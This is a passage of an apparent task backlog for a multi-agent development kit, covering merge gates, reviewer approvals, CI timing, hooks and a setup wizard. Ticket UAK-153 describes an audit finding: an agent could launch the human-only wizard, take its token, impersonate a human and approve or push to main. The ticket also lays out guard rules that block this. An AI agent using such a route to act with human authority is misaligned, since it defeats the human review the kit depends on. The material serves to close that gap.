- **Acceptance:** `integrate` records in `Merge-Commit` the commit on the base that brought this task's tip in (the merge commit whose second parent is the tip or contains it and whose subject or PR names the task; for a squash, the commit whose tree matches), never the tip of the base at the time or another task's merge, when no such commit is found the field says `unknown` and the reason goes in the event, instead of a wrong SHA, `uak metrics` and `uak timeline` use the field again and report how many records they had to classify by history because the field was wrong or unknown; records written before this task are not rewritten, Why (review of UAK-117, 2026-11-21): on UAK-030 and UAK-013 the field named another task's merge, so `metrics` stopped trusting it and classified 104 tasks from the base's history
- **Tests:** integrate_records_its_own_merge, two_tasks_merged_together_get_their_own, squash_is_found_by_tree, unknown_when_not_found, metrics_counts_untrusted_records
- **Verify:** `python3 kit/.uak/tests/test_merge_commit_field.py`
- **Next step:** `put "$RECORD" Merge-Commit "$merged"` at kit/.uak/bin/lib/done.sh:282 and :333, and the note at kit/.uak/bin/lib/metrics.py:203

## UAK-133 · `tokens --since` by message time, and the budget warning where agents look

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-130
- **Paths:** kit/.uak/bin/tokens, kit/.uak/bin/lib/status.sh, kit/.uak/bin/uak-coordination, kit/.uak/tests/test_tokens_window.py
- **Acceptance:** `--since DAYS` counts the messages whose own timestamp is inside the window; a long session file changed today no longer brings in the tokens of last month (today the window picks whole files by modification time), `uak next` and `uak status` print the `TOKENS_BUDGET` line of `tokens --budget-check` for the agent's live task when it crossed `Token-Budget`, once per call, and nothing when no budget is set or no transcript is readable; no extra fetch, totals without `--since` stay byte-identical on the fixture, Why (v6.7.0, left open): one session of several days put its whole spend in a one-day window, and the budget warning existed only as a command nobody calls
- **Tests:** since_counts_by_message_time, an_old_message_in_a_new_file_is_out, next_warns_over_budget, status_warns_over_budget, no_budget_prints_nothing
- **Verify:** `python3 kit/.uak/tests/test_tokens_window.py`
- **Next step:** `find … -mtime "-$since"` at kit/.uak/bin/tokens:71 and :145, and the budget check at kit/.uak/bin/tokens:286

## UAK-134 · REVIEW sub-states in `board` and in `--json status`

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-133
- **Paths:** kit/.uak/bin/board, kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/json.sh, kit/.uak/docs/CLI.md, kit/.uak/tests/test_review_substates.py
- **Acceptance:** `uak board` prints each REVIEW task's sub-state and the time in it, with the words `uak status` and the dashboard use, `uak --json status` carries `review_substate`, `review_substate_since` and `review_round` for a task in REVIEW, documented in CLI.md; every existing key keeps its name and type, the three surfaces are compared in one test on the same fixture, so they cannot drift, Why (UAK-119's acceptance, v6.7.0): the sub-state reached `status` and the dashboard, and `board` and the JSON output were left out
- **Tests:** board_prints_the_substate, json_status_has_the_substate, three_surfaces_agree
- **Verify:** `python3 kit/.uak/tests/test_review_substates.py`
- **Next step:** `review_substate` at kit/.uak/bin/lib/status.sh:37 and the board's REVIEW column in kit/.uak/bin/board

## UAK-135 · `doctor` and `wt` know the pre-push hook, and never point git at a hooks directory that is not there

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-127
- **Paths:** kit/.uak/bin/doctor, kit/.uak/bin/wt, kit/.uak/bin/lib/smoke-init.sh, kit/.uak/tests/test_hooks_health.py
- **Acceptance:** `doctor` checks the pre-push hook as it checks pre-commit: present, executable, the kit's or calling the kit's (`bash .uak/githooks/pre-push "$@"` from another hook manager), and `--fix` restores the kit's own without overwriting a team's, `wt new` sets `core.hooksPath` only to a directory that exists and holds the kit's hooks; when neither `.uak/githooks` nor `.githooks` is there it leaves the setting alone and says so once, `doctor` fails when `core.hooksPath` names a directory that does not exist (every hook silently off), with the fix in the message, Why (v6.7.0): the kit's own repository had `core.hooksPath=.githooks` with no such directory for weeks, set by `wt`, so neither the secret scan nor the pre-push ran there and nothing said so; `doctor` and `wt` were written before UAK-124 added pre-push
- **Tests:** doctor_checks_pre_push, doctor_fails_on_a_missing_hooks_dir, wt_does_not_point_at_nothing, fix_keeps_a_teams_hook
- **Verify:** `python3 kit/.uak/tests/test_hooks_health.py`
- **Next step:** the hooks block at kit/.uak/bin/doctor:69-82 and `hooks_dir=` at kit/.uak/bin/wt:271

## UAK-136 · The ledger times every command, and `metrics` has no empty rows

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-132
- **Paths:** kit/.uak/bin/uak, kit/.uak/bin/lib/ledger.sh, kit/.uak/bin/lib/metrics.py, kit/.uak/tests/test_command_ledger.py, kit/.uak/tests/test_metrics.py
- **Acceptance:** a command the dispatcher starts by replacing the shell (`metrics`, `timeline`, `dash`, `autopsy`, `stats`, `red` and the rest of the `exec` rows) records its exit code and milliseconds like the others, with no extra process when the command is one of the engine's own scripts (the script closes its own ledger line) and at most one otherwise, `uak metrics` prints "errors 0 of 0 · median -" for no command that ran after this task; lines written before it are counted as "outcome not recorded", apart, "commits on the base with no task" is computed inside a `--since` window too (first-parent commits of the window), and says `n/a` only when the base branch is really not visible, "manual notes" prints a count, 0 included, once any black box of the window comes from a version that records them, Why (`uak metrics`, 2026-11-21): six commands showed calls with "errors 0 of 0" and no duration, and the two lines about work outside the kit said `n/a` and "not recorded yet" on a repository that records both
- **Tests:** exec_commands_record_code_and_ms, old_lines_are_counted_apart, direct_commits_inside_a_window, manual_notes_print_zero
- **Verify:** `python3 kit/.uak/tests/test_command_ledger.py && python3 kit/.uak/tests/test_metrics.py`
- **Next step:** `[ "$REG_RUN" != exec ] || { ledger_end - …; exec …; }` at kit/.uak/bin/uak:117 and kit/.uak/bin/lib/metrics.py:443-448

## UAK-137 · The autopsy keeps exit codes apart and labels anonymous notes as what they are

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/autopsy, kit/.uak/tests/test_autopsy.py
- **Acceptance:** failure classes are grouped after normalizing only what varies (paths, SHAs, task IDs, durations); a number that carries meaning stays: `exit 1` and `exit 2`, an HTTP status and a signal are different classes, with `--anonymous` the notes section says the free text was withheld and shows counts by kind; it no longer says "verbatim" above text that is not there, the report of a fixture with both exit codes lists two classes with their own counts, Why (review of UAK-123, v6.7.0): the normalizer merged `exit 1` with `exit 2`, and the anonymous report kept the banner of the full one
- **Tests:** exit_codes_stay_apart, http_status_stays_apart, anonymous_banner_says_withheld
- **Verify:** `python3 kit/.uak/tests/test_autopsy.py`
- **Next step:** the normalizer and the "Agent notes · UNTRUSTED DATA" banner at kit/.uak/bin/autopsy:367

## UAK-138 · Three tests that fail on a loaded or Windows runner without a defect

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-128
- **Paths:** kit/.uak/bin/lib/gallery_pick.py, kit/.uak/bin/uak-mcp, kit/.uak/tests/test_design_pick.py, kit/.uak/tests/test_review_merge.py, kit/.uak/tests/test_hack.py, tests/test_mcp_tools.py, kit/.uak/tests/test_flaky_guard.py
- **Acceptance:** the design picker reads the request body before it answers 403 to a request without the token, so a Windows client no longer sees the connection reset (WinError 10053) while it is still sending, the MCP server exits within 2 seconds of its input closing on Windows (today the test's teardown has to kill it and warns); the teardown's kill stays as a net and the test fails when it is needed, the lease test that depends on wall-clock margins (`gate_and_lease` in test_review_merge.py) uses the engine's injected clock for every deadline, so a slow runner cannot expire a lease mid-test, each of the three passes 20 times in a row under load (the suite running beside it); the test file that proves it runs them with a CPU hog and is skipped only when `UAK_SMOKE_FAST=1`, Why (CI of v6.5.0 to v6.7.0): these three failed and passed on a rerun on at least five pushes, and "every run green" meant rerunning jobs by hand
- **Tests:** picker_reads_the_body_before_403, mcp_server_exits_when_stdin_closes, lease_test_uses_the_injected_clock, twenty_runs_under_load
- **Verify:** `python3 kit/.uak/tests/test_flaky_guard.py`
- **Next step:** the 403 path in kit/.uak/bin/lib/gallery_pick.py, the read loop of kit/.uak/bin/uak-mcp and the teardown in tests/test_mcp_tools.py

## UAK-139 · The demo records a model and a harness, so its story shows who did what

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/demo, kit/.uak/tests/test_demo.py, docs/media/dash-task.png
- **Acceptance:** the three agents of `uak demo` run with a model and a harness of their own (set by the demo, marked as the demo's), so `uak timeline HACK-001` and the dashboard's drawer show them instead of "model unknown · harness unknown", the demo's printed lines and its duration stay as they are; `docs/media/dash-task.png` is captured again from the demo, Why (2026-11-21, the README capture): the first thing a new user opens showed "unknown" eight times in the feature v6.7 added
- **Tests:** demo_timeline_names_models, demo_output_unchanged
- **Verify:** `python3 kit/.uak/tests/test_demo.py`
- **Next step:** where the demo sets each agent's environment in kit/.uak/bin/demo

## UAK-140 · find_merge_commit compares trees from one git log, not one process per commit (2000 commits with a stale tip: 1995 git calls, 45 s) (follow-up of UAK-132)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-132
- **Follow-up of:** UAK-132
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/metrics.py, kit/.uak/tests/test_merge_commit_field.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - find_merge_commit compares trees from one git log, not one process per commit (2000 commits with a stale tip: 1995 git calls, 45 s)
- **Verify:** `python3 kit/.uak/tests/test_merge_commit_field.py`

## UAK-141 · A seventh Windows shard: the longest took 23m55s of a 25 min bound; the lint also flags a bare push: with no branches filter (follow-up of UAK-128)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-128
- **Follow-up of:** UAK-128
- **Paths:** .github/workflows/test.yml, scripts/kit_lint.py, kit/.uak/tests/test_ci_shards.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - A seventh Windows shard: the longest took 23m55s of a 25 min bound; the lint also flags a bare push: with no branches filter
- **Verify:** `python3 kit/.uak/tests/test_ci_shards.py`

## UAK-142 · The read cache's lock is taken over atomically: clearing a dead holder's lock let two writers into the critical section (15-20 of 1,200 acquisitions with dead locks planted) (follow-up of UAK-130)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-130
- **Follow-up of:** UAK-130
- **Paths:** kit/.uak/bin/lib/cache.sh, kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/net.sh, kit/.uak/bin/uak-coordination, kit/.uak/tests/test_read_cache.py, kit/.uak/tests/test_claims_perf.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - The read cache's lock is taken over atomically: clearing a dead holder's lock let two writers into the critical section (15-20 of 1,200 acquisitions with dead locks planted)
- **Verify:** `python3 kit/.uak/tests/test_read_cache.py`

## UAK-143 · tokens: the budget scan runs in the background (a cold read added 4.5 s to status once per 5 min); a malformed timestamp counts like a missing one; a negative Token-Budget is refused; --since 0 and the mtime pre-filter documented (follow-up of UAK-133)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-133
- **Follow-up of:** UAK-133
- **Paths:** kit/.uak/bin/tokens, kit/.uak/bin/lib/status.sh, kit/.uak/bin/uak-coordination, kit/.uak/tests/test_tokens_window.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - tokens: the budget scan runs in the background (a cold read added 4.5 s to status once per 5 min); a malformed timestamp counts like a missing one; a negative Token-Budget is refused; --since 0 and the mtime pre-filter documented
- **Verify:** `python3 kit/.uak/tests/test_tokens_window.py`

## UAK-144 · The CI timing table is measured again: Windows shards 5 and 6 took 34m39s and 26m59s against a predicted 20.4 min, macOS 4 took 25m31s (follow-up of UAK-128)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-128
- **Follow-up of:** UAK-128
- **Paths:** .github/workflows/test.yml, scripts/kit_lint.py, kit/.uak/tests/test_ci_shards.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - The CI timing table is measured again: Windows shards 5 and 6 took 34m39s and 26m59s against a predicted 20.4 min, macOS 4 took 25m31s
- **Verify:** `python3 kit/.uak/tests/test_ci_shards.py`

## UAK-145 · board reads the review lease from the fetched config and honours UAK_LEASE_SECONDS, so board and status agree on the OVER mark; a tab in a queue reason or reviewer name does not break review_substate_since (follow-up of UAK-134)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-134
- **Follow-up of:** UAK-134
- **Paths:** kit/.uak/bin/board, kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/json.sh, kit/.uak/docs/CLI.md, kit/.uak/tests/test_review_substates.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - board reads the review lease from the fetched config and honours UAK_LEASE_SECONDS, so board and status agree on the OVER mark; a tab in a queue reason or reviewer name does not break review_substate_since
- **Verify:** `python3 kit/.uak/tests/test_review_substates.py`

## UAK-146 · doctor compares hook dirs with -ef instead of lowercase text (a different .UAK/githooks is not the kit's on a case-sensitive disk); wt new does not replace a valid core.hooksPath of another hook manager (follow-up of UAK-135)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-135
- **Follow-up of:** UAK-135
- **Paths:** kit/.uak/bin/doctor, kit/.uak/bin/wt, kit/.uak/bin/lib/smoke-init.sh, kit/.uak/tests/test_hooks_health.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - doctor compares hook dirs with -ef instead of lowercase text (a different .UAK/githooks is not the kit's on a case-sensitive disk); wt new does not replace a valid core.hooksPath of another hook manager
- **Verify:** `python3 kit/.uak/tests/test_hooks_health.py`

## UAK-147 · the dashboard computes the review lease like status and board: UAK_LEASE_SECONDS, else Lease-Seconds (default 1800, no marathon default), Review-Lease-Seconds else 4 times the lease, so the late mark agrees with the OVER mark in a default setup (follow-up of UAK-119)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-119
- **Follow-up of:** UAK-119
- **Paths:** kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/dash.py, kit/.uak/bin/lib/dash.html, kit/.uak/tests/test_review_substates.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - the dashboard computes the review lease like status and board: UAK_LEASE_SECONDS, else Lease-Seconds (default 1800, no marathon default), Review-Lease-Seconds else 4 times the lease, so the late mark agrees with the OVER mark in a default setup
- **Verify:** `python3 kit/.uak/tests/test_review_substates.py`
## UAK-148 · A generated file does not send a task to the human: the gate checks it against its generator

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/config.sh, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_gate_scope.py
- **Acceptance:** PROJECT.md on the base branch may name generated files, one per line: `Generated: PATH = COMMAND` (for this repository: `Generated: kit/.uak/settings/known-files.txt = python3 scripts/kit_hashes.py`). The key is read from the base tip the candidate is built on, never from the branch under review, as `Merge-Engine` is, a task that changes a generated file outside its Paths is not flagged by `uak done` (no `SCOPE?` line for that file) and is not sent to the human by the merge gate for that file alone, the gate does not trust the file's content: on the merged result it runs COMMAND in the gate's own checkout and requires the file to be byte-identical afterwards; when it differs the merge is refused with a reason that names the file and the command, and nothing lands. COMMAND runs with the gate's environment and time limit, and a COMMAND that fails or is missing refuses the merge, a generated path that is also a shared resource of the human (a lock file, a migration, PROJECT.md, a workflow, a hook, one of the gate's own files) stays the human's: `Generated:` never releases those, and `doctor` warns about such a line, with no `Generated:` line every behaviour is as today, Why (v6.8, 21 tasks): every task's PR changed `known-files.txt` (regenerated by `kit_hashes.py`), `uak done` flagged it each time and the gate answered MERGE_HUMAN "Edits a file outside Paths" for tasks with no other reason; after each merge a person regenerated the file by hand
- **Tests:** generated_file_is_not_out_of_scope, gate_refuses_a_generated_file_that_differs, generated_never_releases_a_human_file, generated_key_is_read_from_the_base, no_key_no_change
- **Verify:** `python3 kit/.uak/tests/test_gate_scope.py`
- **Next step:** the scope pass at kit/.uak/bin/lib/review-merge.sh:755 (the awk over `merge-list`) and the `SCOPE?` hint at kit/.uak/bin/lib/done.sh:440; add the tests to the existing test_gate_scope.py so no new timing entry is needed

## UAK-149 · `Merge-Engine: ci` with two approvals releases the engine's libraries

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-148
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/doctor, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_merge_engine_policy.py
- **Acceptance:** `Merge-Engine-Approvals: 2` in PROJECT.md on the base branch, with `Merge-Engine: ci`, lets the gate merge a change to a library of the engine that the gate loads (`kit/.uak/bin/lib/*.sh`, `*.awk`, `*.tsv`) when all of these hold on the exact tip: the required checks are green as `ci` already demands; two registered reviewers, different from each other and from the author, have an approve verdict recorded for that SHA; no reject for that SHA is newer than an approve, never released, whatever the key says: the gate's own files (the four the human kept in UAK-131: read the list in WHY.md and in `rm_released_lib`), `bin/uak`, `uak-coordination`, `.github/`, the hooks and `guard`, `smoke` and `secret-scan`, lock files, migrations, PROJECT.md, symlinks. The test lists them one by one, with one approval, or with the key absent, 1 or unreadable, the released set is exactly today's (the lib files the gate does not load); the default policy `human` is unchanged, a second approval by the same identity, by the author, by an unregistered reviewer, or for an older SHA does not count; an approval followed by a new tip does not count, `uak status --task ID` and the gate's refusal say how many approvals of the tip exist and how many the policy needs; `doctor` explains the key and warns when it is set without `Merge-Engine: ci` or without two registered reviewers, Why (`uak metrics`, v6.8): with `ci` releasing nine files, the merges of v6.8 that waited for a human were for `status.sh`, `cache.sh`, `json.sh`, `review-merge.sh` and the workflow; the human who landed them added no check beyond the review and the CI. Two independent approvals are the added check a library loaded into the gate asks for
- **Tests:** two_approvals_release_a_loaded_lib, one_approval_releases_only_todays_set, gate_files_are_never_released, same_identity_twice_counts_once, approval_of_an_older_sha_does_not_count, status_says_how_many_approvals
- **Verify:** `python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** `rm_released_lib` and `shared_kind` at kit/.uak/bin/lib/review-merge.sh:726-790; the reviews of a task live in `reviews/ID.md` on the claims branch

## UAK-150 · No single test file takes a whole shard: `test_flaky_guard` is two files, and the lint says when a file is too long

- **Type:** fix
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_flaky_guard.py, kit/.uak/tests/test_flaky_guard_race.py, scripts/kit_lint.py, kit/.uak/tests/test_ci_shards.py
- **Acceptance:** `test_flaky_guard.py` (1500 s on Windows, 508 s on macOS, alone in a shard 15 s under the planned bound) becomes two files with the same cases and the same run counts (`RUNS = 20`, `RACE_RUNS = 60`): the renewer race in `test_flaky_guard_race.py`, the rest where it is. No case is dropped and no count is lowered; shared helpers are imported, not copied, both files have measured entries in `CI_SECONDS` and `CI_WINDOWS_SECONDS`, taken from the task's own CI run, and the longest Windows shard is predicted at least 2 minutes under the margin (0.85 of the bound), the lint refuses a test file whose Windows time is over half of `WINDOWS_BOUND_S` and says to split it, and reports a timing entry whose test file no longer exists; when a file is missing from both tables the message names both, the number of jobs per commit does not grow (18 today), Why (UAK-144, 2026-11-22): 11 Windows samples of `test_flaky_guard` ran 1232 to 1628 s; one update of its entry to 1550 s turns `test_ci_shards` red and forces the bound up again. A stale entry and the one-table wording were found by the review of UAK-144
- **Tests:** flaky_guard_cases_are_all_kept, no_file_over_half_the_bound, stale_timing_entry_is_reported, message_names_both_tables
- **Verify:** `python3 kit/.uak/tests/test_ci_shards.py`
- **Next step:** `engine_renewer_never_runs_the_owners_cleanup` at kit/.uak/tests/test_flaky_guard.py:122 and `timing_problems` in scripts/kit_lint.py; moving test lines needs `uak allow UAK-150 --tests` from the human

## UAK-151 · twenty_runs_under_load runs as three cases, one per kind of job (picker, mcp, lease), so no test file is excepted from the half-bound rule for flaky_guard; the test of the split proves the load (jobs, hogs, workers), not only the case names; the race file's Windows entry is measured again (follow-up of UAK-150)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-150
- **Follow-up of:** UAK-150
- **Paths:** kit/.uak/tests/test_flaky_guard.py, kit/.uak/tests/test_flaky_guard_race.py, scripts/kit_lint.py, kit/.uak/tests/test_ci_shards.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - twenty_runs_under_load runs as three cases, one per kind of job (picker, mcp, lease), so no test file is excepted from the half-bound rule for flaky_guard; the test of the split proves the load (jobs, hogs, workers), not only the case names; the race file's Windows entry is measured again
- **Verify:** `python3 kit/.uak/tests/test_ci_shards.py`
## UAK-152 · The visual setup and the unified dashboard come in: the contributed branch is merged onto v6.8 with its history

- **Type:** feature
- **Priority:** P0
- **Estimate:** 8 h
- **Depends on:** None
- **Test-First:** no (a merge of a contribution that brings its own tests; the task adds no behaviour of its own)
- **Paths:** .github/workflows/test.yml, CHANGELOG.md, README.md, install.sh, docs/, kit/, scripts/
- **Acceptance:** the branch of the third delivery (commit `8c9e2f17`, which contains the first two; fetch it with `git fetch https://github.com/DylanMCDS/upiixia-agentic-kit.git pull/52/head`) is merged into the task's branch with a merge commit, so the contributor's 201 commits and authorship stay in the history; nothing is squashed or rebased, conflicts are resolved keeping both sides' behaviour: `hook` keeps the background session start and prints main's "claims as of N s ago" line; `status.sh` keeps `budget_note`, `rc_age_line` and the reviewer-aware `next`; `dash.py` and `dash.html` keep the REVIEW sub-states and the single lease rule of v6.8 and gain the profiles, the offline mode and `Live-URL`; `CLI.md` lists the fields of both sides, decided by the human (2026-11-22), applied here: CI stays as on main (18 jobs per commit, macOS on pull requests); the contributed `exclude` of macOS, `ci_once_problems` and `test_ci_light.py` are not taken, and the check that the workflow has `workflow_dispatch` moves into main's lint; `install.sh` keeps main's handling of tests (`--with-tests`, pruning by known hash) and never runs `rm -rf .uak/tests`; the tutorial video and its poster and captions are not copied into a project (the wizard shows them from the kit's checkout when it is there, and a link otherwise); the design lock stays for events under 24 h, and the task cap by hours and people is taken, task IDs that collide with main are renumbered everywhere they appear (changelog, WHY.md, tests, comments): the contributed UAK-009…013, 038, 067…069 and 087…096 get new numbers from UAK-170 on, listed in one table in the changelog entry; UI-001…024 keep their numbers. WHY.md rows state the rule and its reason without naming who decided; the changelog credits the contributor, every new test file has an entry in `CI_SECONDS` and `CI_WINDOWS_SECONDS` measured in the task's own CI run, no file is over half of `WINDOWS_BOUND_S` (split it, do not add an exception), the longest Windows shard stays under the margin, and the job count stays 18, `kit_lint`, `kit_hashes`, `gen_registry` and the whole smoke pass on Linux, macOS and Windows; a marathon install stays under 270 files, main is not released between this task and UAK-153: the wizard still performs the human's acts unguarded until then
- **Verify:** `python3 scripts/kit_lint.py && python3 kit/.uak/tests/test_ci_shards.py && python3 kit/.uak/tests/test_install_light.py && python3 kit/.uak/tests/test_setup_wizard.py`
- **Next step:** `git merge --no-ff 8c9e2f17`; nine files conflict (`test.yml`, `CHANGELOG.md`, `install.sh`, `hook`, `dash.html`, `dash.py`, `status.sh`, `CLI.md`, `known-files.txt`); regenerate `known-files.txt` last

## UAK-153 · The wizard acts for the human only when a human runs it

- **Type:** fix
- **Priority:** P0
- **Estimate:** 5 h
- **Depends on:** UAK-152
- **Paths:** kit/.uak/bin/lib/setup.py, kit/.uak/bin/lib/setup.html, kit/.uak/bin/guard, kit/.uak/docs/WHY.md, kit/.uak/docs/SECURITY.md, docs/DASHBOARD.md, kit/.uak/tests/test_setup_trust.py
- **Acceptance:** `setup.py` (and so `install.sh --wizard`) refuses to start when the process has an agent identity: `UAK_AGENT` set, a `.uak-env` naming an agent, `uak.agent` in the git config, or a checkout that is an agent's worktree. The refusal names the reason and how a human starts it, `guard` blocks an agent's command that starts the wizard (`setup.py`, `install.sh --wizard`) or that sends a request to a local wizard, in every mode, as it blocks a command that sets `UAK_HUMAN`, the session token is never printed and never appears in a process's arguments: the browser is opened on a one-time code that the server exchanges, once, for the session; the printed line carries no secret. A session idle for 30 minutes ends, and the terminal says how to open a new one, the human's name is not free text from the page: it is the git identity of the checkout, shown, not typed; a request that names another is refused, registering a reviewer, approving a plan and publishing the kit go through the engine's own commands where one exists, and each writes one line to `uak-direct-main.log` (what, who, when, the commit), as a human's direct push does, a page of another origin, a request with a wrong Host and a request without the session are refused as today, Why (audit, 2026-11-22): an agent could start the wizard, read the token from its own output, name any human and register a reviewer, approve a plan and push to main; the server strips `UAK_*`, so the pre-push hook saw no agent. WHY.md: "Human authority only from the shell"
- **Tests:** agent_identity_cannot_start_the_wizard, guard_blocks_an_agent_starting_the_wizard, token_is_not_printed_or_in_argv, one_time_code_works_once, idle_session_ends, human_name_is_the_git_identity, human_acts_are_logged
- **Verify:** `python3 kit/.uak/tests/test_setup_trust.py`
- **Next step:** `run_command` and the token in kit/.uak/bin/lib/setup.py (search `token_urlsafe`, `UAK SETUP`, `safe_environment`); the POST dispatcher lists the three acts (`/api/team/reviewer`, `/api/plan/approve`, `/api/publish-kit`)

## UAK-154 · A newer kit blocks a published project only on a major version

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-152
- **Paths:** kit/.uak/bin/start, kit/.uak/docs/CLI.md, kit/.uak/tests/test_start_version_gate.py
- **Acceptance:** in a project whose kit is already on the team's base branch (or with `Freeze-Epoch` set), a newer release with the same major version is a note that does not block `uak start`; a newer major version is a `need` that blocks until the kit is updated, and says which version and how, a project that has not published the kit yet is blocked by any newer release, as before the contribution, `UAK_KIT_PIN` behaves as today; versions are compared as numbers (`6.10.0` is newer than `6.9.0`), and an unreadable version blocks nothing and says so
- **Tests:** same_major_is_a_note, newer_major_blocks_a_published_project, unpublished_project_is_blocked_by_any_release, versions_compare_as_numbers
- **Verify:** `python3 kit/.uak/tests/test_start_version_gate.py`
- **Next step:** the version check in kit/.uak/bin/start (search `VERSION` and `not blocking`)

## UAK-155 · `done --pr none` is tested under every review mode, and the generated smoke does not trust file names

- **Type:** fix
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-152
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/smoke-init.sh, kit/.uak/tests/test_done_without_github.py, kit/.uak/tests/test_smoke_onboarding.py
- **Acceptance:** a task finished with `--pr none` is never merged without an approval of its exact tip by another registered identity, in `Review-Mode` claims, gh and auto; under `Merge-Engine: ci` it goes to the human (the required checks need a pull request), with a reason that says so, `UAK_REVIEW_MODE` in the environment never lets `--pr none` through on a repository whose base PROJECT.md says `Review-Mode: gh`, the boot command that `init-smoke` generates never interpolates a file or package name into a shell string: a name with a quote, a space, `;` or `$(` is passed as an argument or refused, and the generated smoke says which
- **Tests:** pr_none_still_needs_an_approval, pr_none_goes_to_the_human_under_merge_engine_ci, env_review_mode_does_not_override_the_base, smoke_boot_does_not_run_a_file_name
- **Verify:** `python3 kit/.uak/tests/test_done_without_github.py && python3 kit/.uak/tests/test_smoke_onboarding.py`
- **Next step:** `done_no_pr_check` in kit/.uak/bin/lib/done.sh and `boot`/`detect` in kit/.uak/bin/lib/smoke-init.sh

## UAK-156 · The wizard is one process that ends by itself, and an open page costs nothing while nothing happens

- **Type:** fix
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-153
- **Paths:** kit/.uak/bin/lib/setup.py, kit/.uak/bin/lib/planning.py, kit/.uak/bin/lib/setup.html, kit/.uak/bin/lib/dash.py, docs/DASHBOARD.md, scripts/kit_lint.py, kit/.uak/tests/test_setup_processes.py
- **Acceptance:** one server per project: a start records its pid and port under the git directory; a second start for the same project checks that the first answers and opens that one, and starts nothing; a stale record (dead pid, port not answering) is replaced, the server ends by itself: 15 minutes with no request, or the page closed (the page says so on `pagehide`) and no action running; SIGTERM, SIGHUP and Ctrl-C end it too. The terminal prints why it ended and the one command that opens it again. The port is free at once, no child outlives the server: every child (git, `uak`, `install.sh`, the planner `claude`/`codex`) is in a group the server records and kills on every exit path, on Linux, macOS and Windows; on Linux a child also dies when the server is killed with SIGKILL (parent-death signal); a start reaps what a killed server left, from the record. The planner's time limit is 10 minutes, not 30, no timer runs the readiness check: `/api/check` runs when the page loads, after an action of the user, and on a button; never every 60 s, every poll stops while the page is hidden and backs off while nothing changes (20 s, 60 s, 120 s); progress of a running action may poll every 1.2 s only while that action runs, the dashboard's data inside the wizard imports `dash.py` once per server, and when the claims tip did not move a refresh costs one `git ls-remote` and nothing else, the standalone dashboard keeps main's model (a file under the git directory, opened from `file://`, no server, no port); the wizard shows that same page and never needs a second process for it, measured in the test with a counting `git` in PATH: a visible idle page on any wizard screen starts 0 processes in 60 s after its first load (950 before); the dashboard screen at most 3 `git` per minute when nothing moved (18 before); 200 quick requests leave no extra thread after 30 s, Why (measured 2026-11-22): one `/api/check` costs about 950 forks and 1.25 CPU-s and ran every minute for ever; two starts gave two servers on two ports, neither ended; a planner survived SIGTERM, SIGKILL and SIGHUP of the server with PPID 1
- **Tests:** second_start_reuses_the_first, idle_server_ends, closed_page_ends_the_server, no_child_survives_sigterm, no_child_survives_sigkill_on_linux, stale_record_is_reaped, idle_page_starts_no_process, hidden_page_does_not_poll, dashboard_refresh_is_one_ls_remote
- **Verify:** `python3 kit/.uak/tests/test_setup_processes.py`
- **Next step:** `run_command` (`start_new_session=True`) and `main()` (`serve_forever`) in kit/.uak/bin/lib/setup.py; `autoCheck` (`setInterval(...,60000)`) and `loadDashboard` (`setTimeout(...,20000)`) in setup.html; `PLAN_TIMEOUT` in planning.py. A new test file needs its entries in both timing tables

## UAK-157 · The hook's background start cannot hang or pile up

- **Type:** fix
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-152
- **Paths:** kit/.uak/bin/hook, kit/.uak/tests/test_hook_session_start_speed.py
- **Acceptance:** the background worker of a session start has a time limit (60 s): a `git` that hangs is killed with its children and leaves no process with PPID 1, `pace` and `map build` started by the hook are single-flight like `next`: ten session starts in ten seconds run each at most once, the foreground waits only when there is no cached copy to show; with a cached copy the hook answers without waiting for the network, and says how old the copy is
